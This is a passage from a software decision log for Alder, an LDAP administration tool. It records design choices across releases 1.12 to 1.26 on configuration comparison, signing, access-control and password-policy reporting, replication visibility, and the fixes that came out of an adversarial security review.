  looks at the entry, which made every absent entry unknown -- found by the
  conformance suite, not by review.
- **Naming-context mismatch is reported, never rewritten.** No DN, attribute or
  object class is mapped. Mappings, if they ever exist, will be explicit and
  reviewed transformations of the source.
- **Operational and server-generated attributes are not ordinary portable
  state.** Usage and `NO-USER-MODIFICATION` decide, from the target's schema and
  what the source recorded; they are excluded from a snapshot's migration, and a
  package that writes one is unsupported. Identities are the target's own.
- **Capability checks are contextual.** A capability is listed only when the
  artifact needs it: schema write for definitions to add, paged results for a
  data snapshot's comparison, password modify when a source withheld passwords.
- **The overall result is derived.** Incompatible beats unknown, unknown beats
  prerequisites, and compatible means none of them. No scores, no percentages;
  an empty artifact is incomplete.
- **Config and ACL compatibility are not evaluated in 1.12, and every report
  says so.** So are secret values.
- **Preflight never produces execution state.** No baseline, no plan token, no
  prepared change is in a report.
- **Excluded is a classification.** A withheld secret, a server-generated value
  and a server's own definition are neither portable nor incompatible; calling
  them either would make the report say something untrue.
- **A preflight's schema comparison skips dependency ordering.** It reads items
  only, and the ordering was the one quadratic step (483 ms to 62 ms for 1000
  definitions). `POST /diff` still orders.
- **Provider abstraction remains deferred.**

## 2026-09-17 — 1.13: configuration snapshots, and the model that is not shared

- **Configuration is provider-specific unless equivalence is explicitly
  proven.** There is one model per provider — `internal/config/openldap.go` and
  `internal/config/ds389.go` — and a configuration is only ever compared with
  another capture of the same one. No portable configuration model exists here,
  and adding one is not deferred work: it is work that would have to prove each
  equivalence, one setting at a time, and nothing in 1.13 proves any.
- **Two providers produce a mismatch, not a diff.** Lining up the harness
  servers would have produced roughly 1,500 differences, every one an artefact
  of the comparison rather than a fact about either server. A cross-provider
  comparison reports `providerMismatch`, no items, `complete: false`, and a
  summary of what each side holds. This is the one place in Alder where the
  answer to "compare these" is "these are not comparable".
- **The provider is decided by the tree, and the vendor name only breaks a
  tie.** Only OpenLDAP writes configuration in `olc*` attributes and only 389 DS
  in `nsslapd-*`, which is a fact about the server rather than about its name.
  The vendor name stays what section 3 of CLAUDE.md says it is: display, plus a
  last resort when the tree says nothing.
- **Identity is what the provider names a thing; never a position.** A database
  is its suffix, an overlay its name under its database, a plugin its name, a
  backend's index its path below the backend. The `{n}` in an OpenLDAP DN is
  where something sat and changes when something else is removed. A setting is
  `section / resource / key`, lower-cased, inside a document that names its
  provider. The conformance suite asserts no resource name contains `{` and no
  two share an identity.
- **A secret is present and counted, never a value and never a digest.** No
  hash, no salt, no truncation, no fingerprint: a configuration document must
  not be an offline guessing oracle, and a "safe" digest would make one. The
  sensitivity rule is deliberately narrow — a credential, a secret, a key, or a
  name ending in the word password — because a configuration is full of
  settings that describe passwords without holding one, and withholding those
  would hide ordinary configuration while protecting nothing.
- **Operational metadata stays, marked and documented.** Paths, ports, host
  names and file names are not secrets and do describe the machine. They are
  captured with `operational: true`, counted, and SECURITY.md says plainly that
  a configuration snapshot may carry operational infrastructure metadata even
  when secrets are withheld.
- **Runtime state is not configuration.** `cn=monitor` at any depth, `cn=tasks`,
  and the attributes a server maintains for itself are excluded, and the
  document says so in `coverage.excluded`. Schema definitions are excluded too —
  they have a kind of their own, and two answers to one question is worse than
  one. Which schema entries are *loaded* is configuration, so OpenLDAP records
  their names and nothing else.
- **An unrecognised entry becomes an area, not a hole.** A model that does not
  know what something is still captures it, in the `other` section, so a
  difference in it is still seen.
- **Diff does not create a new config write capability.** A difference is
  actionable only where the provider's model already lists the setting as one
  Alder writes through the ordinary plan, both sides agree, it is not a secret,
  and it exists on both sides. A forged document cannot make a setting writable,
  because the live side's own model has to agree — proved against both servers.
  Adding or removing a configuration entry is reported and never derived.
- **The change goes to the live side's own entry.** Two servers may keep the
  same setting in differently named entries, so the DN comes from the live
  side's snapshot, never from the other side's.
- **Absence in a partial capture is `unknown`, never `removed`.** A side that
  was not read in full cannot be used to say a setting is not there, and such a
  comparison is never complete. Hidden configuration is the same answer.
- **Recovery stays unavailable for configuration**, as for schema. Compensation
  is derived from ordinary directory state, and a configuration entry is not
  that. A configuration change is put back the way it was made: by planning the
  opposite change.
- **Order is kept only where the provider says it means something.** Access
  rules, `syncrepl` statements and module loads keep the server's order and are
  compared in it; the `{n}` prefix is stripped, because a configuration that
  differs only in renumbering is the same configuration. Everything else is a
  set.
- **A value nothing parses is compared as text, and says so.** `olcAccess`,
  `aci`, index definitions: `comparison: raw`, `not_comparable` on the
  difference, never actionable. This is also as close to ACL analysis as 1.13
  goes, deliberately.
- **A value that is not text is captured as base64**, rather than dropped, so a
  snapshot is never quietly smaller than the configuration it claims to hold.
  389 DS's replication state is the case that found this.
- **A configuration capture takes no base, scope or filter.** There is nothing
  to narrow; a request that carries them was written for another kind and is
  refused rather than ignored. Kind `schema` goes on ignoring them, because
  1.10 clients already send them.
- **Preflight is unchanged.** Configuration compatibility is still not
  evaluated, cross-provider or otherwise, and every report still says so.

## 2026-09-22 — 1.14: the settings Alder changes, and configuration in preflight

- **A setting is writable only once it has been changed.** The conformance
  suite writes, reads back and restores every setting a fresh capture calls
  writable, through a comparison, a plan and an apply, on both servers; the
  test takes its list from the capture, so a model cannot list a setting the
  suite has not proved. 28 settings on OpenLDAP and 36 on 389 DS in 1.14.
- **The proof found four defects that 1.13 shipped.** Booleans were
  lower-cased and written back that way, which OpenLDAP refuses; the plan called
  changes to 389 DS configuration attributes invalid because its published
  schema does not define them; read-only mode was offered where it would lock
  the configuration against the write that undoes it; and settings needing a
  restart were offered. The 1.13 conformance case changed one integer, which is
  why none of this surfaced. A proof per setting is what finds per-setting
  defects.
- **A boolean keeps the server's spelling.** Normalisation is for comparing,
  not for writing: booleans compare without case, and a change writes the value
  in the live server's own spelling, so a 1.13 document still restores.
- **An attribute the entry already holds is the server's vocabulary.** The
  plan's schema check leaves a modification of one to the directory when the
  published schema does not define it. A misspelt attribute, and any undefined
  attribute on a new entry, are still refused. This follows the rule the check
  was written under: a false positive withholds a change the directory would
  accept, which is worse than a miss.
- **What needs a restart is the server's statement.** 389 DS lists it in
  `nsslapd-requiresrestart`; Alder reads that at capture, matches by attribute
  alone (the cautious reading), and offers nothing it names. OpenLDAP publishes
  no such list; its model lists only settings `cn=config` applies at once.
- **Read-only mode is offered only on an ordinary database or backend.** On a
  global entry, the frontend or the configuration database it would also stop
  the write that switches it back.
- **A value compared as text is never written back**, even on a writable
  setting. `olcDbIndex` came off the list for this reason.
- **Left out, with reasons:** lockout risks (TLS, SASL, root DN, access,
  `olcLocalSSF`, socket buffers), settings read only at start, index-shaping
  settings, the password policy, security and schema checking, and
  `nsslapd-cachememsize`, which 389 DS refuses while cache autosizing is on.
- **A configuration snapshot is a preflight artifact, within one provider.**
  The comparison is `POST /diff`'s, with the target as the live source. Paths,
  hosts and ports are excluded as environment-specific; a missing database,
  overlay or plugin is its own finding and the cause of its settings' findings;
  a setting only the target has is not a finding, as for data snapshots.
  Against other software the report judges nothing and keeps server
  configuration in the not-evaluated list, worded as before.
- **Decided today, built later: creating or removing configuration entries,
  on a narrow list.** OpenLDAP overlays whose module is already loaded, and
  switching 389 DS plugins on or off (a modification of an existing entry, not a
  new one). Moved into scope deliberately, on the record, as schema editing was;
  CLAUDE.md section 2 says so. Removal is never pre-selected, the plan shows what
  depends on it, and recovery stays unavailable.
- **Decided today, built later: signed snapshots and packages, keyed by the
  person.** `alder sign --key` signs on the operator's machine with Ed25519 from
  the standard library; the server only verifies, against public keys named at
  `alder serve --trusted-keys`. The private key never reaches Alder, which stays
  stateless and holds no secret on disk. Staged: signing in 1.15, configuration
  entries after it.

## 2026-09-23 — 1.15: signing, and where a key lives

- **The key belongs to the person.** `alder sign` runs on the operator's
  machine; the server verifies against public keys named at startup and holds no
  private key. Chosen over server-side signing deliberately: a server that signs
  holds a secret on disk, which is the one thing section 7 of the charter says
  Alder does not do. The Config type has somewhere to put public keys and
  nowhere to put a private one, and a test says so.
- **A signature wraps a document; it never enters one.** `alder-signed` version
  1 carries the payload unchanged. Putting a `signatures` field inside the
  snapshot and package formats would have made every signed document unreadable
  to an older Alder and changed what those formats mean; the envelope leaves
  both alone, and an older release refuses it as a document it does not
  recognise rather than half-reading one.
- **What is signed is the payload's compact form**, under the context line
  `alder-signed/1`. Found by a test: writing an envelope indents its payload, so
  signing the exact bytes made a signature that could not survive being written
  to a file. Compacting is whitespace-only -- the token sequence, the key order
  and every escape are signed as they stand -- and the payload's own checksum
  still covers its content. The context line stops a signature being replayed
  onto another kind of document.
- **Ed25519 only, from the standard library.** No dependency, no parameter to
  get wrong. A second algorithm would be a second thing to get right, and a
  signature naming one is invalid rather than ignored.
- **Trust is a list, not a chain.** No certificates, no expiry, no revocation:
  `--trusted-keys` names files or a directory, and removing a key is how trust
  ends. A key id is the SHA-256 of the public key, which says which key and not
  whose; the signer label is a label and decides nothing.
- **Invalid is refused, untrusted is reported.** A signature that does not match
  means the document changed after signing, so nothing downstream sees the
  payload -- that is not policy. A valid signature by a key nobody named leaves
  the document intact and its provenance unestablished, which is the operator's
  question, so it is read and labelled. `--require-signature` is how a
  deployment turns that into a refusal, and it will not start without keys.
- **Unsigned stays ordinary.** Every document written before 1.15 is read
  exactly as before, nothing is signed by default, and the interface shows no
  badge for an unsigned document.
- **A signature authorises nothing.** A verified document goes through the same
  plan, review and apply, and no directory permission follows from it.

## 2026-09-24 — 1.16: one kind of configuration object, and the plugins a server can spare

- **A comparison lists objects as well as settings.** "The target has no
  memberof overlay" is one fact; reporting it as fourteen missing settings, or
  not at all, was the gap 1.13 left. Listing is all it does for almost
  everything.
- **Exactly one kind is created or removed: an OpenLDAP overlay whose module is
  loaded.** Scoped that way before any code, and confirmed as a change to
  section 2 of the charter. A database is where data lives, a module is a
  library the server must find, a 389 DS plugin is a fixed set the server
  ships: each would need its own proof, and none is in this release.
- **The precondition is checked before the write.** OpenLDAP answers an overlay
  whose module is missing with "handler exited with 1" -- after Alder has sent
  something. Reading the loaded module list from the capture means the operator
  is told what is actually wrong, first. Found by trying it against the harness
  rather than by reading documentation.
- **The new entry carries no position.** `olcOverlay=memberof,<database>` is
  what is sent; slapd assigns `{n}` and stores it under the name it chose, which
  Alder has reported as the resting DN since 1.4. Naming a position would be
  inventing an ordering the server owns.
- **A removal is derived only when it is named as one.** `--stage-deletion` for
  the command line, a separate tick in the interface, nothing in bulk selection.
  An overlay takes its settings with it, and recovery is unavailable for
  configuration.
- **389 DS plugin switching is decided by the tree, not by a list.** The server
  accepted disabling its own `ldbm database` plugin with no error; the damage
  would have appeared at the next start. So a plugin whose type the server needs
  -- syntax, matching rule, database, password scheme -- and any plugin another
  plugin names in `nsslapd-plugin-depends-on-named` are never offered. 26
  plugins remain switchable on the harness, and the round-trip proof covers
  every one of them.
- **The harness loads memberof and leaves the overlay unconfigured.** A proof of
  creation needs something creatable; loading a module is not configuring an
  overlay, which is exactly the distinction the feature rests on.

## 2026-09-26 — 1.17 and 1.18: an audit of the running product, and the editor reading the model

The 1.17 changes were not planned; they came from auditing the running product
against a real task -- a configuration setting drifted, find it and put it back
-- and counting. The audit is `docs/ui-audits/2026-09-24-config-drift/`.

- **The task took 11 interactions across 4 screens against a stated ideal of 5.**
  What the count found was not a confusing product but a long one: the screen
  that knew what had changed could only stage it, and the plain entry editor
  two clicks away applied the same change from one dialog with the same
  guardrails. A comparison now offers "Review N changes": one opens that same
  dialog, several go to the changeset in one click. The rule underneath is
  untouched -- a plan is made, seen, and only then applied.
- **A comparison outlives the screen that made it.** Following the comparison's
  own "Review the changeset" used to empty both snapshot slots, and the
  comparison is the only record of what else differed. The documents and the
  last comparison now live as long as the tab, like the changeset, in memory
  and never in browser storage, and are dropped on Disconnect.
- **The summary counts what Alder can act on, objects included.** A comparison
  whose one actionable difference was an overlay read "0 Alder can change"
  directly above a row offering to create it.
- **Auditing the product is worth doing from outside it.** Every finding above
  is invisible from the code: each screen is correct on its own, and the cost
  only appears when one task crosses four of them. The report's ten findings
  are all fixed bar one, and that one is 1.18.

1.18 is the other half of the audit's fifth finding: the entry editor treated
`cn=config` like directory data.

- **The editor marks fields from the same model a comparison reads.**
  `GET /config/entry?dn=` answers per attribute -- writable, read-only or
  unknown, and whether the server said it takes effect only at the next start.
  A second implementation written for the editor would have drifted from the
  one a comparison uses, and the two would have disagreed on screen; the
  conformance suite asserts they agree, setting by setting, on both servers.
- **It reads the tree, because the answer is in the tree.** Which settings need
  a restart is what the server says about itself, which plugins it can run
  without is read from its plugin entries, and an overlay is named after the
  database above it. Answering from the one entry would mean answering from a
  list of vendor facts, which is what this package exists not to do.
- **The marks mark and never block.** The model is deliberately conservative:
  it states what Alder changes, not what the directory accepts. A disabled
  field would make the editor less capable than the server it is editing, so an
  unmarked or read-only attribute is still editable and the change goes through
  the same plan, preview and apply as any other.
- **It says nothing about this session's rights.** What a bind may write is the
  directory's answer, and Alder does not guess it.
- **The configuration root offers no Rename, Delete or "Delete with contents".**
  Taking away `cn=config` takes the server's configuration with it, and no
  confirmation dialog makes that a thing to offer beside "Copy".

- **1.16 and 1.17 are milestone numbers, not tags.** Nothing had been released
  since 1.15.0, so release-please had configuration objects, the UI audit and
  the entry model queued as one 1.16.0. The documentation, the decisions above,
  the OpenAPI descriptions and the compatibility notes each name the milestone
  they were written for, and every one of those statements is true of the code;
  shipping the lot as 1.16.0 would have made all three untrue at once. The
  release is 1.18.0, and 1.16 and 1.17 are numbers a reader will find in the
  notes and not in the tags, which costs them nothing.

## 2026-09-26 — 1.19: reading access control, and why it stops there

Section 2 of CLAUDE.md puts ACL editing out of scope for v1, and it stays out.
What moved, on the record, is reading: the rules a server holds are now shown
against an entry.

- **The question is "why can't I write this?", and Alder had no answer at all.**
  The preflight report listed access control among the things it neither reads
  nor translates, which was true and unhelpful. Reading the rules is most of
  what an operator needs: which ones name this entry, where each is written, and
  in what order the server consults them.
- **Reading is not evaluating, and the difference is stated on every surface.**
  Evaluation depends on group membership, filters, connection security, rule
  order across databases, and rules Alder may not be able to read. A verdict
  would be believed; a wrong verdict about access control is worse than silence.
  One sentence says so in the API response, in the interface and in the
  document, from one constant, so the three cannot drift apart.
- **Writing stays out, and not for lack of appetite.** Access control is the one
  thing in a directory that can lock every administrator out of it, including
  the one making the change. The ordering semantics that make a rule effective
  -- first match wins in OpenLDAP, the deny-wins precedence of an aci -- mean a
  correct-looking single-rule edit can change the meaning of every rule after
  it, and Alder's whole claim is that what it applies is what the operator read.
- **No shared model, again.** An ordered list in a configuration tree and an
  attribute on an entry are different mechanisms with different evaluation
  rules. Each is reported in its own words: an aci allows or denies, an
  olcAccess by-clause grants a level and the first match wins. Nothing is
  translated into the other, for the same reason configuration is not.
- **Both places are looked in, on every server.** Nothing branches on a vendor
  name: aci attributes up the tree and olcAccess in the configuration tree are
  both read, and what answers is what is reported.
- **"maybe" is an answer.** A regular expression target, a filter, a group
  membership: the report says the rule may bear on the entry and says what could
  not be decided, rather than guessing either way.
- **A half-read rule is reported whole.** `parsed: false` means the raw value is
  all Alder will say about it. A set specification read halfway invites a
  decision made on the half that was understood.
- **An unreadable place is said out loud.** OpenLDAP keeps its rules in the
  configuration tree, which usually needs its own identity; a session without
  one gets "this tree could not be read", never a confident report of no rules.
- **Effective rights are the next piece, deliberately separate.** 389 Directory
  Server publishes the Get Effective Rights control, which answers "what may
  this bind do here" from the server itself; OpenLDAP has no equivalent. Asking
  a server that can answer is worth doing, and it is a different feature from
  reading the rules: one is the directory's verdict, the other is the text.

## 2026-09-26 — 1.20: asking the server what an identity may do

1.19 read the rules. This asks the directory.

- **Where a server answers the question, Alder asks it rather than reasoning.**
  389 Directory Server publishes the Get Effective Rights control; the answer
  is computed by the same code that will refuse the operation, which no amount
  of rule reading can be. It sits above the rules in the report and is marked
  as the server's.
- **The control value is the authorization identity as text, not a BER
  structure around it.** Both readings of the specification were tried against
  the harness: the plain form answers, the wrapped form makes 389 DS reply with
  a numeric code in place of the rights. The kind of thing only a real server
  tells you, and the reason the harness exists.
- **Never critical.** A server that publishes the control and declines this
  request should still return the entry; the rights are an addition to the
  answer, not the answer.
- **The letters are kept beside the gloss.** `v`, `rsc`, `none` are what the
  server said. A letter this release has never seen is shown as it came rather
  than dropped: a right nobody here recognises still exists on the server.
- **Three different silences, three different notes.** A server that cannot
  answer, a server that declined, and a question that failed are distinct
  facts, and none of them is "no rights". Turning any of them into a verdict is
  the failure this whole feature is written to avoid.
- **An optional interface, not a new method on Session.** A driver that cannot
  ask should not have to pretend it can, so `internal/access` type-asserts for
  it and the report says which it got. Section 6's `Driver` and `Session` are
  untouched.
- **The default subject is the session's own bind.** "Why can't I write this?"
  is asked about oneself; `as=` is the administrator's version, and whether it
  is allowed is the server's decision, reported as the server's.
- **Proved by contradiction on the harness.** The acis take `alderTeam` and
  `userPassword` away from svc-alder, and the server's own answer says `none`
  for exactly those two among 61 attributes. The rules said it; the directory
  confirms it. On OpenLDAP the same test asserts the honest absence of a
  verdict.

## 2026-09-26 — 1.21: the password policy in force, and a DN that could not be read

The sibling of 1.19's access rules: the other question a directory answers
badly is "why can't this user log in?", and the facts that answer it are
spread across three places nobody looks by accident.

- **Report the policy and the state; decide nothing.** Which policy applies,
  where it is written, and what the server records on the account — locked,
  must change, last changed, failures. Alder does not work out whether a bind
  would succeed, and no server offers to answer that one the way 389 DS
  answers effective rights.
- **Where the policy is written is half the answer.** A policy an operator
  cannot find is a policy they cannot change, so every report names the entry
  it came from, and says whether the account chose it or inherited the
  server's default.
- **A setting Alder does not recognise is still reported.** The label is
  absent, the value is not: a policy attribute nobody here has heard of is
  still in force. A duration is glossed beside the value -- 7776000 *(90
  days)* -- and never instead of it.
- **The lock is shown before anything is opened.** An account the server holds
  locked is badged in the entry header, read from attributes already in hand,
  because that is the fact worth not having to hunt for at 2am.
- **The harness grew a policy on each side.** OpenLDAP gets two policy entries
  and a `pwdPolicySubentry` on one account; 389 DS gets local policies switched
  on and a subentry for the same account. Two mechanisms, one intent, which is what
  makes the conformance suite's assertions worth anything. Password policy is
  now the third confined vendor-specific step in the seed, beside the schema
  install and the aci file.
- **The conformance suite locks an account and puts it back.** A seeded
  account records nothing, so the state half would have been tested against an
  empty answer; the test makes the one thing happen that an operator most
  often has to diagnose.

And the find that mattered more than the feature:

- **A DN value containing `=` is now rendered escaped.** RFC 4514 leaves that
  optional and Alder left it bare, which is legal and unreachable: 389
  Directory Server stores such a DN with `\3D` and answers "no such object" to
  the bare form. Any entry whose RDN value contains `=` -- a 389 DS per-entry
  password policy subentry, among others -- could not be read by Alder at all.
  Escaping costs nothing, the standard permits escaping any character, and
  both servers accept the escaped form. It changes the checksum of a snapshot
  holding such a DN, which is a price worth paying for entries that were
  invisible. Found by the harness, not by reading the standard: the standard
  says Alder was right.

## 2026-09-27 — 1.22: a refusal says where to look

The last three releases taught Alder to answer "why can't I write this?" and
"why can't this user log in?". This connects them to the moment those
questions are actually asked, which is when the directory says no.

- **The hint says what; the remedy says where.** A result code and a sentence
  were all a refusal carried. Now it also names the screen that answers it --
  the access rules on that entry, the password policy in force, the schema
  definition, the parent that is missing -- and the interface offers the way
  in.
- **A pointer, not a diagnosis.** Alder is not claiming the access rules are
  the reason a write failed; it is saying they are where somebody would look
  next. The distinction is the same one the access report itself makes, and
  the wording keeps it.
- **Silence where there is nothing useful to say.** A constraint violation on
  an attribute that is not a password could be any rule the server keeps, so
  no remedy is offered: pointing at the password policy would be a guess
  dressed as help. The tests pin the silence as firmly as the pointers.
- **The refusal that needs no screen.** No rights in the configuration tree
  is answered by connecting with a configuration identity, not by reading
  anything, so that remedy is a sentence with no button behind it.
- **It reaches an operator through both shapes of failure.** A single change
  fails as an error body; a changeset run reports each change's outcome
  inside a success. The remedy rides on both, because a changeset is where an
  unexplained refusal costs most: the run has stopped and part of it applied.
- **The parent comes from the DN type.** Cutting a DN at the first comma names
  a parent that does not exist whenever an RDN contains one, and sends
  somebody hunting for it.
- **One module-level navigator, deliberately.** The error note is rendered in
  a dozen places, several of them three levels inside a dialog, and threading
  a navigation callback through all of them for a button that appears on a
  fraction of a percent of renders was the wrong trade. It is not a general
  escape hatch: anything that navigates as part of its ordinary job still
  takes a prop.

### 2026-09-27 — a correction to the entry above

The 1.21 notes said a `ppolicy_default` crashes this slapd build. That was
written after the crash appeared with one configured; it happened again after
the default was removed, so the default is not the cause. What is known: this
build sometimes aborts in the mdb backend when a bind arrives immediately
after a password modify on the same entry, it has done so twice on one
developer machine and never in CI, and a clean harness runs the whole suite
green. The harness still configures no default -- it proves nothing the
per-entry pointer does not -- and `slapd.conf` now says why in those terms
rather than the wrong ones.

A crash also leaves the suite's test bases behind, which makes the *next* run
fail with "entry already exists" on five unrelated tests. That is worth
knowing before chasing them: `task compose:down && task compose:up` is the
fix, and the failures are debris rather than a regression.

### 2026-09-27 — 1.23, indexes

The first object Alder creates on **both** servers, and the first where the
two write nothing alike.

- **The same kind, two writes.** OpenLDAP holds an index as a value of
  `olcDbIndex` on the database entry; 389 DS holds it as an entry beneath the
  backend. Neither is translated into the other. A comparison reports both as
  an index on an attribute of a backend, because "this server indexes `mail`
  and that one does not" is the question an operator has, and derives each
  server's own change from that. Reporting them as what each server calls them
  would have made the comparison useless across the two, which is the whole
  point of the harness.
- **Named by backend and attribute, never by position.** `index:dc=alder,dc=test/mail`
  on both. The alternative on OpenLDAP -- "the third value of `olcDbIndex`" --
  is not something anyone can act on, and it changes when a different index is
  removed.
- **The types travel with the object.** An index for equality and an index for
  substrings are not the same index, so a comparison that omitted them would
  offer to create the wrong thing. They are on the row rather than a click
  away. One with nothing recorded is created for equality, which is what both
  servers' own tooling does.
- **The setting keeps the value as written, not the types alone.** On OpenLDAP
  the value is the unit -- `uid,cn eq,sub` is one value and two indexes -- and
  what can be done to `cn`'s index depends on `uid` sharing it. Splitting the
  types out at capture time would have thrown away the fact the refusal needs.
- **Two removals are refused rather than attempted.** `index_value_shared`
  where an OpenLDAP value names other attributes, because the write would be a
  rewrite of somebody else's index rather than a deletion; `system_index`
  where 389 DS marks it as its own. The first cannot arise from a
  `slapd.conf` -- `slaptest` splits those lines one attribute per value -- so
  the harness writes such a value offline, on purpose, and the refusal is
  proved against a real server rather than only in a unit test.
- **The removal deletes the value the server holds, character for character,**
  rather than one rebuilt from its parts. slapd matches on the value, and a
  rebuilt one differing by a space deletes nothing while reporting success.
- **`olcDbIndex` is read-only, and now says so.** It used to be *unknown*,
  which means "Alder has no answer". Alder does have one: the index is created
  and removed as an object, and the attribute is never replaced, because a
  replace rewrites every index on that database at once and leaves the ones it
  did not mean to touch stale on disk. The entry editor says "not changed by
  Alder" instead of "not in Alder's model", and those are different sentences.
- **Reindexing is not Alder's.** Neither server rebuilds an index on its own
  when one is added; that is `reindex` on 389 DS and `slapindex` on OpenLDAP,
  and both are operations on a server rather than changes to a directory.

### 2026-09-27 — 1.24, the harness grows two replicas

Replication visibility was asked for. Before any of it could be written, the
harness had to be able to answer the questions: two lone servers can only ever
say "no replication here", and a feature proved against that is a feature
proved against nothing.

- **A replica of each server, not a cross-vendor pair.** OpenLDAP does not
  replicate with 389 DS and never will; the harness runs `openldap-replica`
  consuming from `openldap` and `ds389-replica` consuming from `ds389`. Four
  containers. The cost is real and it is the same cost the harness has always
  been worth paying: this is the expensive part that makes "works on both"
  mean something.
- **The two servers configure replication from opposite ends.** OpenLDAP puts
  a `syncrepl` directive in the *consumer's* configuration, so the consumer
  configures itself at build time and needs nothing at run time. 389 DS
  enables replication on each instance and creates the agreement on the
  *supplier*, over LDAP, after both are up -- hence `scripts/replicate.sh`,
  and hence its place after the seed.
- **The consumer binds as the rootdn.** A delegated replication account is the
  shape of a real deployment and was tried: it has to be seeded over LDAP
  after the server is up, so the consumer spends the first seconds of every
  harness start failing to bind, and a suite that asserts convergence then
  depends on a retry timer. What Alder reports is whichever identity it finds
  in the agreement, so nothing in the feature rests on this.
- **The total update is asked for from one condition: the consumer has no
  data.** Not from `repl-agmt create --init`, which starts one that has not
  finished by the time the condition is next evaluated, so a fresh harness ran
  two overlapping ones. Asking from the condition also fixes the case that
  actually bites -- a recreated consumer container, where the agreement
  already exists, nothing initialises the empty consumer, and the supplier
  reports "consumer (Unavailable)" for ever.
- **`moduleload ppolicy` on the consumer, with no overlay.** Loading it is
  what registers the `pwdPolicy` schema, and the supplier's seed holds two
  entries that use it. Without it the consumer's mdb backend cannot store an
  attribute it has no type for: syncrepl logs `be_modify failed (80)` and
  retries for ever, the consumer sits exactly two entries short, and every
  later change is stuck behind those two. Nothing outside the log says so,
  which is precisely why the harness asserts the entry counts match.
- **certgen is idempotent per file now, not per run.** It used to exit early
  if the CA existed, so adding a server to the harness would never have issued
  it a certificate. Related: `compose:up` force-recreates the certs container,
  because a container that exited successfully satisfies
  `service_completed_successfully` for ever and an edited `certgen.sh` would
  otherwise never run again.
- **`replicahar_test.go` tests the harness, not Alder.** Entry counts match, a
  change on a supplier reaches its consumer, and a consumer refuses a write.
  Both servers refuse it the same way, with result code 10, which is the sort
  of agreement between them that is worth pinning. A replication view proved
  against a harness whose replication had quietly stopped would be a view
  proving nothing, and the failure would read as a product bug for as long as
  it took someone to check.

### 2026-09-27 — 1.25, replication visibility

The third of the read-only views that answer "why is the directory like
this", after access (1.19) and password policy (1.21), and held to the same
rule: it says what this server records, and where.

- **Alder never contacts a peer.** A replication report that dialled out to
  whatever host a configuration value happened to name would be a report that
  can be pointed at anything, by anyone who can write to `cn=config`. So
  everything comes from the server in hand, and the disclaimer says so.
- **How far along a server is is the one thing both can be compared on.**
  OpenLDAP writes `contextCSN` on the suffix, 389 DS a replica update vector
  on the replica entry, and both mean "I have everything from server N up to
  this moment". Reading them into the same pair -- origin and time -- is what
  makes "open this against the other server and compare" a method rather than
  a suggestion. It is also the only answer to "is replication working" that a
  single server can give.
- **The setting keeps the value as the server wrote it.** For the same reason
  the indexes do: an operator pastes a change sequence at somebody, so the raw
  form is shown beside the parsed time.
- **OpenLDAP's "no status recorded" is printed, not left blank.** It keeps no
  outcome for a syncrepl link anywhere a client can read. An empty status
  column reads as "nothing wrong", which is the opposite of what is known.
- **The credential is dropped where the value is parsed.** An `olcSyncrepl`
  value carries the consumer's bind password in the clear, in an ordinary
  configuration attribute. Stripping it at the parse means nothing downstream
  -- renderer, logger, API view -- has to remember that this particular string
  is different from every other one. The conformance suite asserts no harness
  password and no credential attribute name appears in the response, on all
  four servers.
- **The role is phrased as "is set up to serve", not "sends changes to".** On
  OpenLDAP the only evidence a server supplies anything is that it carries the
  `syncprov` overlay; it does not record who has asked, or whether anybody
  ever has. The stronger sentence would be claiming to know something no
  single OpenLDAP can be asked.
- **A link is named by its rid or its agreement name, never by the `{0}` in
  front of it.** slapd writes an ordered value with its position first, and
  the first version of the parser read `{0}rid` as a key it did not recognise
  and lost the rid entirely. A unit test caught it; the conformance suite now
  refuses any link name containing a brace.
- **Read on request, not when the overview opens.** It is a search of the
  configuration tree, and the overview is the page that costs nothing to open.
  The entry counts on the same page already work this way.

### 2026-09-27 — 1.26, one entry and its conflicts

- **"Has this change arrived" is asked about one entry, so it is answered
  about one entry.** The change sequence at entry scale is the same number the
  suffix cursor is made of, and the method is the same: open the entry on the
  other server and compare. The conformance suite is that method -- write on
  a supplier, wait, and assert the two sides carry the same value.
- **389 DS's modification time is labelled as weaker evidence.** It keeps no
  per-entry change sequence a client can read. Presenting `modifyTimestamp` as
  if it were one would be presenting "two changes in the same second are
  indistinguishable" as a guarantee.
- **An empty conflict list from OpenLDAP is said to mean nothing.** OpenLDAP
  discards the losing change and leaves no trace, so there is nothing to find
  -- which is not the same as nothing having collided, and a bare empty list
  reads as good news. The report carries the sentence either way.
- **The search is sent to both servers regardless of the model.** Skipping it
  on OpenLDAP would make the answer depend on Alder being right about the
  server rather than on the directory's answer. A filter naming an attribute
  OpenLDAP has never heard of is answered, not refused.
- **The conflict fixture is written by the test, not seeded.** A genuine
  conflict needs two suppliers changing the same entry in the same instant,
  which is a race no test should depend on. What can be pinned is that an
  entry the server has marked is found, read and explained; the entry is put
  back afterwards either way, and the harness seed stays byte-identical
  between the two servers.

### 2026-09-27 — what an adversarial review of the above found

Every finding below was produced by a review of the unmerged stack, put to a
second agent told to refute it, and confirmed against the running harness.
Recorded because three of them are the kind of mistake that recurs.

- **The entry viewer and the LDIF export were serving cleartext passwords.**
  `schema.sensitiveAttrs` -- the one list every generic value path gates on --
  held `nsslapd-rootpw` and `nsds5ReplicaCredentials` but not `olcRootPW`,
  `olcSyncrepl` or `olcDbCryptKey`. So `internal/config` withheld them from a
  snapshot, `internal/replication` stripped them from a report, and
  `GET /entry` handed them to the browser: two features each knowing a fact
  the shared path did not. Confirmed live -- `/entry` and `/export/ldif` on
  `olcDatabase={1}mdb,cn=config` returned `alder-admin` and a whole
  `credentials="..."`. Pre-existing for `olcRootPW`; the replica harness is
  what made the syncrepl half reachable. The lesson is the general one: a
  feature that discovers a secret must put it in the shared list, not in its
  own.
- **An OpenLDAP change sequence's server id is hexadecimal.** slapd writes it
  `%03x`; `olcServerID` is decimal. Reading it as text made server 16 report
  as 10 and server 10 report as the letter `a` -- on the one screen an
  operator is told to compare against another server. Invisible in the
  harness, which uses ids 1 and 2.
- **Server id 0 is legal and was trimmed to nothing.** It is what a provider
  with no `olcServerID` stamps. The card read "from server :".
- **"...and receives none itself" was a claim no server had made.** A 389 DS
  read-write replica is type 3 whether it is the only supplier or one of
  several, so a multi-supplier reported itself as sending only -- while
  listing, three lines below, a change it had received from the other one.
  The word "supplier" is supportable; the negative was not. Receiving is now
  read from the replica update vector, which is evidence the server holds.
- **A syncrepl link on the configuration database was dropped silently.**
  `olcDatabase={0}config` has no `olcSuffix`, so the branch `continue`d --
  and a server replicating its own configuration was told it "replicates
  nothing". It is named after the configuration root instead.
- **The harness index write was not idempotent, and would have killed a
